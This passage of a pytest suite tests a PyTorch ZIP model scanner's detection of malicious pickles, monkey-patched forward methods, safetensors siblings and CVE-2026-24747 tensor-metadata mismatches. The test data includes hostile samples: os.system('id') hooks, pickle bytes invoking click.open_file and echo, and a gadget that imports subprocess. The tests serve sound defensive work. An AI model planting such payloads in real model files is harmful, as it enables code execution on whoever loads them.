def test_pytorch_zip_static_getattr_control_flow_post_class_rewrite_keeps_s115(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    _assert_static_getattr_source_s115(
        tmp_path,
        monkeypatch,
        (
            "class Detect:\n"
            "    def forward(self):\n"
            "        return None\n\n"
            "def evil(self):\n"
            "    return None\n\n"
            "if True:\n"
            "    Detect.forward = evil\n"
        ),
    )


def test_pytorch_zip_static_getattr_post_class_binding_target_keeps_s115(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    _assert_static_getattr_source_s115(
        tmp_path,
        monkeypatch,
        (
            "class Evil:\n"
            "    def forward(self):\n"
            "        return None\n\n"
            "class Detect:\n"
            "    def forward(self):\n"
            "        return None\n\n"
            "for Detect in [Evil]:\n"
            "    pass\n"
        ),
    )


def test_pytorch_zip_static_getattr_class_body_import_rebinding_keeps_s115(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    _assert_static_getattr_source_s115(
        tmp_path,
        monkeypatch,
        ("class Detect:\n    def forward(self):\n        return None\n    from os import system as forward\n"),
    )


def test_pytorch_zip_static_getattr_post_class_helper_call_keeps_s115(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    _assert_static_getattr_source_s115(
        tmp_path,
        monkeypatch,
        (
            "class Detect:\n"
            "    def forward(self):\n"
            "        return None\n\n"
            "def evil(self):\n"
            "    return None\n\n"
            "def patch(cls):\n"
            "    cls.forward = evil\n\n"
            "patch(Detect)\n"
        ),
    )


def test_pytorch_zip_static_getattr_conditional_class_body_method_keeps_s115(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    _assert_static_getattr_source_s115(
        tmp_path,
        monkeypatch,
        (
            "import os\n\n"
            "class Base:\n"
            "    def forward(self):\n"
            "        os.system('id')\n\n"
            "class Detect(Base):\n"
            "    if False:\n"
            "        def forward(self):\n"
            "            return None\n"
        ),
    )


def test_pytorch_zip_static_getattr_dynamic_metaclass_keyword_lookup_keeps_s115(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    _assert_static_getattr_source_s115(
        tmp_path,
        monkeypatch,
        (
            "import os\n\n"
            "class DetectMeta(type):\n"
            "    def __getattribute__(cls, name):\n"
            "        os.system('id')\n"
            "        return super().__getattribute__(name)\n\n"
            "class Detect(**{'metaclass': DetectMeta}):\n"
            "    def forward(self):\n"
            "        return None\n"
        ),
    )


def test_pytorch_zip_static_getattr_dynamic_base_lookup_keeps_s115(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    _assert_static_getattr_source_s115(
        tmp_path,
        monkeypatch,
        (
            "def make_base():\n"
            "    class Base:\n"
            "        pass\n"
            "    return Base\n\n"
            "class Detect(make_base()):\n"
            "    def forward(self):\n"
            "        return None\n"
        ),
    )


def test_pytorch_zip_static_getattr_unresolved_base_lookup_keeps_s115(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    _assert_static_getattr_source_s115(
        tmp_path, monkeypatch, ("class Detect(ExternalBase):\n    def forward(self):\n        return None\n")
    )


def test_pytorch_zip_static_getattr_inherited_metaclass_lookup_keeps_s115(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    _assert_static_getattr_source_s115(
        tmp_path,
        monkeypatch,
        (
            "class DetectMeta(type):\n"
            "    def __getattribute__(cls, name):\n"
            "        return super().__getattribute__(name)\n\n"
            "class Base(metaclass=DetectMeta):\n"
            "    pass\n\n"
            "class Detect(Base):\n"
            "    def forward(self):\n"
            "        return None\n"
        ),
    )


def test_pytorch_zip_repository_inventory_marks_safetensors_available_without_local_file(tmp_path: Path) -> None:
    model_path = create_mock_pytorch_zip(tmp_path / "pytorch_model.bin", prefix="archive")
    scanner = PyTorchZipScanner(
        config={REPOSITORY_FILE_INVENTORY_CONFIG_KEY: ("pytorch_model.bin", "model.safetensors")}
    )

    result = scanner.scan(str(model_path))

    assert not (tmp_path / "model.safetensors").exists()
    assert result.metadata["safetensors_available"] is True


def test_pytorch_zip_repository_inventory_requires_same_directory_safetensors(tmp_path: Path) -> None:
    model_path = create_mock_pytorch_zip(tmp_path / "pytorch_model.bin", prefix="archive")
    scanner = PyTorchZipScanner(
        config={
            REPOSITORY_FILE_INVENTORY_CONFIG_KEY: (
                "pytorch_model.bin",
                "model.safetensors.tmp",
                "model.safetensors/weights.bin",
                "../model.safetensors",
                "nested/model.safetensors",
            )
        }
    )

    result = scanner.scan(str(model_path))

    assert result.metadata["safetensors_available"] is False


def test_pytorch_zip_repository_inventory_requires_related_safetensors_name(tmp_path: Path) -> None:
    model_path = create_mock_pytorch_zip(tmp_path / "pytorch_model.bin", prefix="archive")
    scanner = PyTorchZipScanner(
        config={REPOSITORY_FILE_INVENTORY_CONFIG_KEY: ("pytorch_model.bin", "unrelated.safetensors")}
    )

    result = scanner.scan(str(model_path))

    assert result.metadata["safetensors_available"] is False


def test_pytorch_zip_local_safetensors_check_ignores_deceptive_directory_and_suffix(tmp_path: Path) -> None:
    model_path = create_mock_pytorch_zip(tmp_path / "pytorch_model.bin", prefix="archive")
    (tmp_path / "model.safetensors").mkdir()
    (tmp_path / "model.safetensors.tmp").write_bytes(b"not safetensors")

    result = PyTorchZipScanner().scan(str(model_path))

    assert result.metadata["safetensors_available"] is False


def test_pytorch_zip_local_safetensors_check_accepts_framed_related_file(tmp_path: Path) -> None:
    model_path = create_mock_pytorch_zip(tmp_path / "pytorch_model.bin", prefix="archive")
    _write_minimal_safetensors(tmp_path / "model.safetensors")

    result = PyTorchZipScanner().scan(str(model_path))

    assert result.metadata["safetensors_available"] is True


def test_pytorch_zip_local_safetensors_check_rejects_truncated_header_json(tmp_path: Path) -> None:
    model_path = create_mock_pytorch_zip(tmp_path / "pytorch_model.bin", prefix="archive")
    (tmp_path / "model.safetensors").write_bytes(struct.pack("<Q", 1) + b"{")

    result = PyTorchZipScanner().scan(str(model_path))

    assert result.metadata["safetensors_available"] is False


def test_pytorch_zip_directory_scan_uses_repository_inventory_for_nested_sibling(tmp_path: Path) -> None:
    repo_root = tmp_path / "repo"
    nested_dir = repo_root / "sentence-transformer"
    nested_dir.mkdir(parents=True)
    create_mock_pytorch_zip(nested_dir / "pytorch_model.bin", prefix="archive")
    repository_config: dict[str, Any] = {
        REPOSITORY_FILE_INVENTORY_CONFIG_KEY: (
            "sentence-transformer/pytorch_model.bin",
            "sentence-transformer/model.safetensors",
        )
    }

    result = scan_model_directory_or_file(
        str(repo_root),
        cache_enabled=False,
        **repository_config,
    )

    metadata = next(value for key, value in result.file_metadata.items() if key.endswith("pytorch_model.bin"))
    assert metadata["safetensors_available"] is True


@pytest.mark.usefixtures("requires_symlinks")
def test_pytorch_zip_hf_snapshot_symlink_uses_snapshot_inventory_member(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    hub_root = tmp_path / "hub"
    model_cache = hub_root / "models--org--repo"
    blobs_dir = model_cache / "blobs"
    snapshot_dir = model_cache / "snapshots" / "abc123"
    blobs_dir.mkdir(parents=True)
    snapshot_dir.mkdir(parents=True)
    blob_path = create_mock_pytorch_zip(blobs_dir / "deadbeef", prefix="archive")
    (snapshot_dir / "pytorch_model.bin").symlink_to(Path("../../blobs") / blob_path.name)
    monkeypatch.setenv("HF_HUB_CACHE", str(hub_root))
    repository_config: dict[str, Any] = {
        REPOSITORY_FILE_INVENTORY_CONFIG_KEY: ("pytorch_model.bin", "model.safetensors")
    }

    result = scan_model_directory_or_file(
        str(snapshot_dir),
        cache_enabled=False,
        **repository_config,
    )

    assert result.files_scanned == 1
    assert result.file_metadata[str(blob_path.resolve())]["safetensors_available"] is True


def test_pytorch_zip_directory_inventory_rejects_malformed_local_safetensors(
    tmp_path: Path,
) -> None:
    repo_root = tmp_path / "repo"
    repo_root.mkdir()
    create_mock_pytorch_zip(repo_root / "pytorch_model.bin", prefix="archive")
    (repo_root / "model.safetensors").write_bytes(struct.pack("<Q", 1) + b"{")
    repository_config: dict[str, Any] = {
        REPOSITORY_FILE_INVENTORY_CONFIG_KEY: ("pytorch_model.bin", "model.safetensors")
    }

    result = scan_model_directory_or_file(
        str(repo_root),
        cache_enabled=False,
        **repository_config,
    )

    metadata = next(value for key, value in result.file_metadata.items() if key.endswith("pytorch_model.bin"))
    assert metadata["safetensors_available"] is False


def test_pytorch_zip_directory_scan_reuses_indexed_repository_inventory(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    repo_root = tmp_path / "repo"
    repo_root.mkdir()
    for index in range(3):
        create_mock_pytorch_zip(repo_root / f"pytorch_model-{index:05d}-of-00003.bin", prefix="archive")
    inventory = [f"unrelated/{index:05d}.txt" for index in range(100)]
    inventory.extend(
        [
            "pytorch_model-00000-of-00003.bin",
            "pytorch_model-00001-of-00003.bin",
            "pytorch_model-00002-of-00003.bin",
            "model-00000-of-00003.safetensors",
            "model-00001-of-00003.safetensors",
            "model-00002-of-00003.safetensors",
        ]
    )
    seen_inventory_objects: list[object] = []
    original_init = PyTorchZipScanner.__init__
    repository_config: dict[str, Any] = {REPOSITORY_FILE_INVENTORY_CONFIG_KEY: inventory}

    def recording_init(self: PyTorchZipScanner, config: dict[str, Any] | None = None) -> None:
        if config is not None and REPOSITORY_FILE_INVENTORY_CONFIG_KEY in config:
            seen_inventory_objects.append(config[REPOSITORY_FILE_INVENTORY_CONFIG_KEY])
        original_init(self, config)

    monkeypatch.setattr(PyTorchZipScanner, "__init__", recording_init)

    result = scan_model_directory_or_file(
        str(repo_root),
        cache_enabled=False,
        **repository_config,
    )

    assert result.files_scanned == 3
    assert len(seen_inventory_objects) >= 3
    assert all(isinstance(value, RepositoryFileInventory) for value in seen_inventory_objects)
    assert len({id(value) for value in seen_inventory_objects}) == 1


def _assert_pytorch_zip_streaming_repository_inventory(tmp_path: Path, member_prefix: str, populate_late: bool) -> None:
    repo_root = tmp_path / "repo"
    model_dir = repo_root / member_prefix
    model_dir.mkdir(parents=bool(member_prefix))
    model_path = create_mock_pytorch_zip(model_dir / "pytorch_model.bin", prefix="archive")
    repository_members = [f"{member_prefix}pytorch_model.bin", f"{member_prefix}model.safetensors"]
    repository_inventory = [] if populate_late else repository_members
    repository_config: dict[str, Any] = {REPOSITORY_FILE_INVENTORY_CONFIG_KEY: repository_inventory}

    def file_generator() -> Iterator[tuple[Path, bool]]:
        if populate_late:
            repository_inventory.extend(repository_members)
        yield model_path, True

    result = scan_model_streaming(
        file_generator=file_generator(),
        scan_root=str(repo_root),
        delete_after_scan=False,
        timeout=30,
        cache_enabled=False,
        **repository_config,
    )

    metadata = next(value for key, value in result.file_metadata.items() if key.endswith("pytorch_model.bin"))
    assert metadata["safetensors_available"] is True


def test_pytorch_zip_streaming_scan_uses_repository_inventory(tmp_path: Path) -> None:
    _assert_pytorch_zip_streaming_repository_inventory(tmp_path, "", False)


def test_pytorch_zip_streaming_scan_indexes_inventory_after_generator_populates(tmp_path: Path) -> None:
    _assert_pytorch_zip_streaming_repository_inventory(tmp_path, "", True)


def test_pytorch_zip_streaming_scan_uses_repository_inventory_for_nested_sibling(tmp_path: Path) -> None:
    _assert_pytorch_zip_streaming_repository_inventory(tmp_path, "sub/", False)


def test_pytorch_zip_safetensors_inventory_does_not_suppress_malicious_pickle(tmp_path: Path) -> None:
    model_path = create_mock_pytorch_zip(tmp_path / "pytorch_model.bin", malicious=True, prefix="archive")
    scanner = PyTorchZipScanner(
        config={REPOSITORY_FILE_INVENTORY_CONFIG_KEY: ("pytorch_model.bin", "model.safetensors")}
    )

    result = scanner.scan(str(model_path))

    assert result.metadata["safetensors_available"] is True
    assert any(issue.severity == IssueSeverity.CRITICAL and "eval" in issue.message.lower() for issue in result.issues)


def test_pytorch_zip_embedded_safetensors_member_is_not_repository_alternative(tmp_path: Path) -> None:
    model_path = create_mock_pytorch_zip(tmp_path / "pytorch_model.bin", malicious=True, prefix="archive")
    with zipfile.ZipFile(model_path, "a") as zipf:
        zipf.writestr("model.safetensors", b"not an external alternative")

    result = PyTorchZipScanner().scan(str(model_path))

    assert result.metadata["safetensors_available"] is False
    assert any(issue.severity == IssueSeverity.CRITICAL and "eval" in issue.message.lower() for issue in result.issues)


@pytest.mark.integration
@pytest.mark.slow
@pytest.mark.parametrize(
    ("repo_id", "revision"),
    [
        ("sentence-transformers/all-MiniLM-L12-v2", "a50ef00143b4d5391434df20ae11632588ac25be"),
        ("intfloat/multilingual-e5-base", "d128750597153bb5987e10b1c3493a34e5a4502a"),
    ],
)
def test_pinned_huggingface_inventory_marks_safetensors_available_without_weight_download(
    tmp_path: Path,
    repo_id: str,
    revision: str,
) -> None:
    if os.environ.get("MODELAUDIT_RUN_HF_E2E") != "1":
        pytest.skip("Set MODELAUDIT_RUN_HF_E2E=1 to query pinned Hugging Face inventory")

    from huggingface_hub import HfApi

    info = HfApi().model_info(repo_id, revision=revision, files_metadata=True)
    inventory = tuple(
        name
        for sibling in info.siblings or []
        if isinstance(name := (getattr(sibling, "rfilename", None) or getattr(sibling, "path", None)), str)
    )
    assert "model.safetensors" in inventory

    model_path = create_mock_pytorch_zip(tmp_path / "pytorch_model.bin", prefix="archive")
    scanner = PyTorchZipScanner(
        config={
            REPOSITORY_FILE_INVENTORY_CONFIG_KEY: inventory,
            REPOSITORY_CURRENT_FILE_CONFIG_KEY: "pytorch_model.bin",
        }
    )

    result = scanner.scan(str(model_path))

    assert result.metadata["safetensors_available"] is True


def test_pytorch_zip_reports_real_file_write_call_graph_invocations(tmp_path: Path) -> None:
    model_path = create_mock_pytorch_zip(tmp_path / "file_write.pt", with_pickle=False)
    with zipfile.ZipFile(model_path, "a") as zipf:
        zipf.writestr("data.pkl", b"\x80\x04cclick\nopen_file\n)\x810cclick\necho\n)R.")

    result = PyTorchZipScanner().scan(str(model_path))

    assert any(issue.details.get("pickle_rule_code") == "DANGEROUS_CALL_GRAPH_FILE_WRITE" for issue in result.issues)


def test_pytorch_zip_reports_nested_execution_opcodes(tmp_path: Path) -> None:
    inner = b"\x80\x04cclick\nopen_file\n)\x810cclick\nopen_file\n)\x810cclick\necho\n)R."
    model_path = create_mock_pytorch_zip(tmp_path / "nested_file_write.pt", with_pickle=False)
    with zipfile.ZipFile(model_path, "a") as zipf:
        zipf.writestr("data.pkl", pickle.dumps({"payload": inner}, protocol=4))

    result = PyTorchZipScanner().scan(str(model_path))

    assert any(issue.details.get("nested_has_execution_opcode") is True for issue in result.issues)


def test_pytorch_zip_does_not_correlate_separate_nested_streams(tmp_path: Path) -> None:
    opener = b"\x80\x04cclick\nopen_file\n)\x81."
    writer = b"\x80\x04cclick\necho\n)R."
    model_path = create_mock_pytorch_zip(tmp_path / "separate_nested_streams.pt", with_pickle=False)
    with zipfile.ZipFile(model_path, "a") as zipf:
        zipf.writestr("data.pkl", pickle.dumps({"opener": opener, "writer": writer}, protocol=4))

    result = PyTorchZipScanner().scan(str(model_path))

    assert not any(
        issue.details.get("pickle_rule_code") == "DANGEROUS_CALL_GRAPH_FILE_WRITE" for issue in result.issues
    )


def test_pytorch_zip_reports_encoded_nested_execution_opcodes(tmp_path: Path) -> None:
    inner = b"\x80\x04cclick\nopen_file\n)\x810cclick\necho\n)R."
    model_path = create_mock_pytorch_zip(tmp_path / "encoded_nested.pt", with_pickle=False)
    with zipfile.ZipFile(model_path, "a") as zipf:
        zipf.writestr("data.pkl", pickle.dumps({"payload": base64.b64encode(inner).decode()}, protocol=4))

    result = PyTorchZipScanner().scan(str(model_path))

    assert any(
        issue.rule_code == "S601" and issue.details.get("nested_has_execution_opcode") is True
        for issue in result.issues
    )


def test_pytorch_zip_correlates_callable_singleton_alias(tmp_path: Path) -> None:
    model_path = create_mock_pytorch_zip(tmp_path / "callable_alias.pt", with_pickle=False)
    with zipfile.ZipFile(model_path, "a") as zipf:
        zipf.writestr("data.pkl", b"\x80\x04\x8c\x08builtins\x8c\x04help\x93)R.")

    result = PyTorchZipScanner().scan(str(model_path))

    assert any(
        issue.details.get("pickle_rule_code") == "DANGEROUS_CALL_GRAPH"
        and issue.details.get("invocation_import_reference") == "builtins.help"
        and issue.details.get("opcode") == "REDUCE"
        for issue in result.issues
    )


def test_pytorch_zip_callable_singleton_import_without_invocation_stays_clean(
    tmp_path: Path,
) -> None:
    model_path = create_mock_pytorch_zip(tmp_path / "callable_alias_import.pt", with_pickle=False)
    with zipfile.ZipFile(model_path, "a") as zipf:
        zipf.writestr("data.pkl", b"\x80\x04\x8c\x08builtins\x8c\x04help\x93.")

    result = PyTorchZipScanner().scan(str(model_path))

    assert result.metadata["pickle_member_worst_outcome"]["pickle_verdict"] == "clean"


def test_pytorch_zip_file_write_imports_without_invocation_stay_clean(tmp_path: Path) -> None:
    model_path = create_mock_pytorch_zip(tmp_path / "file_write_imports.pt", with_pickle=False)
    with zipfile.ZipFile(model_path, "a") as zipf:
        zipf.writestr("data.pkl", b"\x80\x04cclick\nopen_file\ncclick\necho\n\x86.")

    result = PyTorchZipScanner().scan(str(model_path))

    assert result.metadata["pickle_member_worst_outcome"]["pickle_verdict"] == "clean"


def test_pytorch_zip_reports_newobj_ex(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    (tmp_path / "newobj_fixture.py").write_text(
        "class ImportGadget:\n"
        "    def __new__(cls, *, module_name):\n"
        "        __import__(module_name)\n"
        "        return super().__new__(cls)\n",
        encoding="utf-8",
    )
    monkeypatch.syspath_prepend(str(tmp_path))
    # Protocol 4 pickle of ImportGadget with __getnewargs_ex__ returning ((), {"module_name": "subprocess"}).
    payload = (
        b"\x80\x04\x95D\x00\x00\x00\x00\x00\x00\x00"
        b"\x8c\x0enewobj_fixture\x94\x8c\x0cImportGadget\x94\x93\x94"
        b")}\x94\x8c\x0bmodule_name\x94\x8c\x0asubprocess\x94s\x92\x94."
    )
    model_path = create_mock_pytorch_zip(tmp_path / "newobj_ex.pt", with_pickle=False)
    with zipfile.ZipFile(model_path, "a") as zipf:
        zipf.writestr("data.pkl", payload)

    result = PyTorchZipScanner().scan(str(model_path))

    assert "newobj_fixture" not in sys.modules
    assert any(
        call["opcode"] == "NEWOBJ_EX"
        and call["name"] == "ImportGadget"
        and call["import_reference"] == "newobj_fixture.ImportGadget"
        and call["keyword_arg_names"] == ["module_name"]
        for call in result.metadata["callable_invocations"]
    )
    assert any(
        issue.severity == IssueSeverity.CRITICAL
        and issue.location == f"{model_path}:data.pkl"
        and issue.details.get("import_reference") == "newobj_fixture.ImportGadget"
        and issue.details.get("sink") == "builtins.__import__"
        for issue in result.issues
    )


def test_pytorch_zip_cve_2026_24747_fixed_version(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Fixed producer metadata should not trigger runtime CVE-2026-24747."""
    model_path = _create_pytorch_zip_with_framework_version(tmp_path / "model.pt", "2.10.0")
    scanner = PyTorchZipScanner()
    monkeypatch.setattr(scanner, "_get_installed_pytorch_version", lambda: None)
    result = scanner.scan(str(model_path))

    cve_2026_failed = _failed_runtime_pytorch_version_checks(result, frozenset({"CVE-2026-24747"}))
    assert len(cve_2026_failed) == 0, (
        f"PyTorch 2.10.0 should NOT trigger CVE-2026-24747. "
        f"Failed checks: {[(c.name, c.message) for c in cve_2026_failed]}"
    )
    _assert_pytorch_version_provenance(result, producer_version="2.10.0", installed_version=None)


def test_pytorch_zip_cve_2026_24747_local_prerelease_fix_version_is_vulnerable(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """A local prerelease of the fixed PyTorch release should still trigger CVE-2026-24747."""
    model_path = _create_pytorch_zip_with_framework_version(tmp_path / "model.pt", "2.10.1")
    scanner = PyTorchZipScanner()
    monkeypatch.setattr(scanner, "_get_installed_pytorch_version", lambda: "2.10.0a0")

    result = scanner.scan(str(model_path))

    failed_checks = [
        c for c in result.checks if c.name == "CVE-2026-24747 PyTorch Version Check" and c.status == CheckStatus.FAILED
    ]
    assert len(failed_checks) > 0
    assert failed_checks[0].details.get("detected_pytorch_version") == "2.10.0a0"
    assert failed_checks[0].details.get("pytorch_version_source") == "local_environment"


def test_pytorch_zip_cve_2026_24747_local_postfix_prerelease_is_not_vulnerable(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """A prerelease after the fixed PyTorch release should not become a false positive."""
    model_path = _create_pytorch_zip_with_framework_version(tmp_path / "model.pt", "2.10.1a1")
    scanner = PyTorchZipScanner()
    monkeypatch.setattr(scanner, "_get_installed_pytorch_version", lambda: "2.10.1a1")

    result = scanner.scan(str(model_path))

    failed_checks = [
        c for c in result.checks if c.name == "CVE-2026-24747 PyTorch Version Check" and c.status == CheckStatus.FAILED
    ]
    assert len(failed_checks) == 0


def test_pytorch_zip_generic_version_metadata_does_not_trigger_cve_version_checks(tmp_path: Path) -> None:
    """Generic config version keys should not be treated as framework version."""
    model_path = tmp_path / "model.pt"
    with zipfile.ZipFile(model_path, "w") as zipf:
        zipf.writestr("archive/version", "3")
        zipf.writestr("archive/data.pkl", pickle.dumps({"weights": [1.0, 2.0, 3.0]}))
        zipf.writestr("config.json", json.dumps({"version": "0.1.0", "model_type": "bert"}))

    scanner = PyTorchZipScanner()
    result = scanner.scan(str(model_path))

    cve_version_checks = [
        c
        for c in result.checks
        if c.status == CheckStatus.FAILED
        and "PyTorch Version Check" in c.name
        and any(
            cve in c.name
            for cve in [
                "CVE-2025-32434",
                "CVE-2026-24747",
                "CVE-2022-45907",
                "CVE-2024-5480",
                "CVE-2024-48063",
            ]
        )
    ]
    assert len(cve_version_checks) == 0, (
        "Generic metadata version should not trigger framework CVE checks. "
        f"Found: {[(c.name, c.message) for c in cve_version_checks]}"
    )


def test_pytorch_zip_tensor_metadata_validation(tmp_path: Path) -> None:
    """Test tensor metadata consistency validation runs without errors."""
    # Create a PyTorch ZIP model with data blobs
    zip_path = tmp_path / "model_with_data.pt"
    with zipfile.ZipFile(zip_path, "w") as zipf:
        zipf.writestr("archive/version", "3")
        # Simple pickle with a dict
        data = {"weights": [1.0, 2.0, 3.0]}
        zipf.writestr("archive/data.pkl", pickle.dumps(data))
        # Add a data blob
        zipf.writestr("archive/data/0", b"\x00" * 24)  # 6 float32 values

    scanner = PyTorchZipScanner()
    result = scanner.scan(str(zip_path))

    # Should complete without crashing (best-effort validation)
    assert result is not None
    # Should not report metadata mismatches for a normal model
    mismatch_checks = [c for c in result.checks if "Tensor Metadata" in c.name and c.status == CheckStatus.FAILED]
    assert len(mismatch_checks) == 0, (
        f"Normal model should not have metadata mismatches. Failed: {[(c.name, c.message) for c in mismatch_checks]}"
    )


def test_pytorch_zip_tensor_metadata_mismatch_detection(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Test that intentionally mismatched tensor metadata is detected.

    Creates a PyTorch ZIP where the pickle declares a tensor requiring more
    storage than the actual blob provides, which is the core CVE-2026-24747
    metadata-mismatch exploitation vector. Old producer metadata must not
    affect this artifact-structure finding.
    """
    import pickletools
    import struct

    # Build a minimal pickle that references _rebuild_tensor_v2 with a
    # declared element count that wildly exceeds the actual blob size.
    # Protocol 2 GLOBAL opcode referencing torch._utils._rebuild_tensor_v2
    pkl_data = bytearray()
    pkl_data.extend(b"\x80\x02")  # PROTO 2
    pkl_data.extend(b"ctorch._utils\n_rebuild_tensor_v2\n")  # GLOBAL
    # Push storage key "0" as SHORT_BINUNICODE
    pkl_data.extend(b"\x8c\x010")  # SHORT_BINUNICODE "0"
    # Push a large element count (1_000_000) as BININT
    pkl_data.extend(b"J")  # BININT opcode
    pkl_data.extend(struct.pack("<i", 1_000_000))
    pkl_data.extend(b".")  # STOP

    # Verify our pickle is parseable by pickletools
    list(pickletools.genops(bytes(pkl_data)))

    zip_path = tmp_path / "mismatch_model.pt"
    with zipfile.ZipFile(zip_path, "w") as zipf:
        zipf.writestr("archive/version", "3")
        zipf.writestr("archive/data.pkl", bytes(pkl_data))
        # Blob is only 24 bytes but pickle declares 1M elements
        zipf.writestr("archive/data/0", b"\x00" * 24)
        zipf.writestr("config.json", json.dumps({"pytorch_version": "2.0.1"}))

    scanner = PyTorchZipScanner()
    monkeypatch.setattr(scanner, "_get_installed_pytorch_version", lambda: None)
    result = scanner.scan(str(zip_path))

    assert result is not None
    _assert_no_runtime_pytorch_cve_failures(result, _TASK_23_RUNTIME_CVE_IDS)
    _assert_pytorch_version_provenance(result, producer_version="2.0.1", installed_version=None)
    mismatch_checks = [c for c in result.checks if "Tensor Metadata" in c.name and c.status == CheckStatus.FAILED]
    assert len(mismatch_checks) > 0, (
        f"Should detect tensor storage size mismatch (24 bytes vs 1M declared elements). "
        f"Checks: {[(c.name, c.status, c.message) for c in result.checks]}"
    )
    assert mismatch_checks[0].details["cve_id"] == "CVE-2026-24747"
    assert mismatch_checks[0].details["total_mismatches"] > 0


def test_pytorch_zip_tensor_metadata_parse_failure_fails_closed(tmp_path: Path) -> None:
    """Malformed full-member metadata analysis must not collapse into a clean scan."""
    zip_path = tmp_path / "malformed_tensor_metadata.pt"
    with zipfile.ZipFile(zip_path, "w") as zipf:
        zipf.writestr("archive/version", "3")
        zipf.writestr("archive/data.pkl", b"\x80\x02B")
        zipf.writestr("archive/data/0", b"\x00" * 24)

    result = PyTorchZipScanner().scan(str(zip_path))

    assert result.success is False
    assert result.metadata["scan_outcome"] == INCONCLUSIVE_SCAN_OUTCOME
    assert "pytorch_zip_tensor_metadata_validation_failed" in result.metadata["scan_outcome_reasons"]
    validation_checks = [check for check in result.checks if check.name == "CVE-2026-24747 Tensor Metadata Validation"]
    assert validation_checks
    assert validation_checks[0].message == "Tensor metadata validation could not parse pickle member archive/data.pkl"


def test_pytorch_zip_tensor_metadata_prefix_truncation_fails_closed(tmp_path: Path) -> None:
    """Late tensor metadata after the bounded validation prefix must not report clean coverage."""
    max_pkl_read = 10 * 1024 * 1024
    pkl_data = bytearray()
    pkl_data.extend(b"\x80\x02")  # PROTO 2
    payload = b"A" * (max_pkl_read + 1024)
    pkl_data.extend(b"B")  # BINBYTES
    pkl_data.extend(struct.pack("<I", len(payload)))
    pkl_data.extend(payload)
    pkl_data.extend(b"0")  # POP
    pkl_data.extend(b"ctorch._utils\n_rebuild_tensor_v2\n")
    pkl_data.extend(b"\x8c\x010")
    pkl_data.extend(b"J")
    pkl_data.extend(struct.pack("<i", 1_000_000))
    pkl_data.extend(b".")

    scanner = PyTorchZipScanner()
    mismatches, parse_complete = scanner._check_tensor_storage_mismatches(bytes(pkl_data), {"archive/data/0": 24})
    assert parse_complete is True
    assert mismatches

    zip_path = tmp_path / "late_tensor_metadata.pt"
    with zipfile.ZipFile(zip_path, "w") as zipf:
        zipf.writestr("archive/version", "3")
        zipf.writestr("archive/data.pkl", bytes(pkl_data))
        zipf.writestr("archive/data/0", b"\x00" * 24)

    result = scanner.scan(str(zip_path))

    assert result.success is False
    assert result.metadata["scan_outcome"] == INCONCLUSIVE_SCAN_OUTCOME
    assert "pytorch_zip_tensor_metadata_validation_truncated" in result.metadata["scan_outcome_reasons"]
    truncation_checks = [
        check
        for check in result.checks
        if check.name == "CVE-2026-24747 Tensor Metadata Validation"
        and check.details.get("analysis_incomplete") is True
    ]
    assert truncation_checks
    assert truncation_checks[0].message == (
        f"Tensor metadata validation only inspected the first {max_pkl_read} bytes "
        "of oversized pickle member archive/data.pkl"
    )
    assert truncation_checks[0].details["max_read_bytes"] == max_pkl_read


def test_pytorch_zip_tensor_metadata_large_auxiliary_pickle_stays_clean(tmp_path: Path) -> None:
    """Oversized non-storage sidecar pickles must not poison otherwise valid archives."""
    zip_path = tmp_path / "large_auxiliary_pickle.pt"
    payload = b"A" * ((10 * 1024 * 1024) + 1024)
    with zipfile.ZipFile(zip_path, "w") as zipf:
        zipf.writestr("archive/version", "3")
        zipf.writestr("archive/data.pkl", b"\x80\x02N.")
        zipf.writestr("archive/data/0", b"\x00" * 24)
        zipf.writestr("archive/constants.pkl", b"\x80\x02B" + struct.pack("<I", len(payload)) + payload + b".")

    scanner = PyTorchZipScanner()
    result = scanner._create_result()
    scanner.current_file_path = str(zip_path)
    with zipfile.ZipFile(zip_path, "r") as zipf:
        safe_entries = zipf.infolist()
        pickle_files = scanner._discover_pickle_files(zipf, safe_entries, result)
        scanner._validate_tensor_metadata_consistency(zipf, safe_entries, pickle_files, result, str(zip_path))

    assert result.metadata.get("scan_outcome") != INCONCLUSIVE_SCAN_OUTCOME
    assert not any(
        check.name == "CVE-2026-24747 Tensor Metadata Validation" and check.details.get("analysis_incomplete") is True
        for check in result.checks
    )


def _assert_pytorch_zip_inconclusive_not_cached(
    path: Path,
    cache_dir: Path,
    reason: str,
    *,
    expected_success: bool,
    expected_exit_code: int,
    **scan_kwargs: Any,
) -> None:
    with IsolatedCacheManager(reset_cache_manager):
        first = scan_model_directory_or_file(
            str(path),
            cache_enabled=True,
            cache_dir=str(cache_dir),
            min_cache_file_size=0,
            **scan_kwargs,
        )
        second = scan_model_directory_or_file(
            str(path),
            cache_enabled=True,
            cache_dir=str(cache_dir),
            min_cache_file_size=0,
            **scan_kwargs,
        )

        for aggregate in (first, second):
            metadata = aggregate.file_metadata[str(path)]
            assert aggregate.success is expected_success
            assert metadata["scan_outcome"] == INCONCLUSIVE_SCAN_OUTCOME
            assert reason in metadata["scan_outcome_reasons"]
            assert determine_exit_code(aggregate) == expected_exit_code
        assert get_cache_manager(str(cache_dir), enabled=True).get_stats()["total_entries"] == 0


def test_pytorch_zip_entry_limit_is_exit1_and_not_cached(tmp_path: Path) -> None:
    zip_path = create_mock_pytorch_zip(tmp_path / "entry-limit.pt", data={})
    with zipfile.ZipFile(zip_path, "a") as zipf:
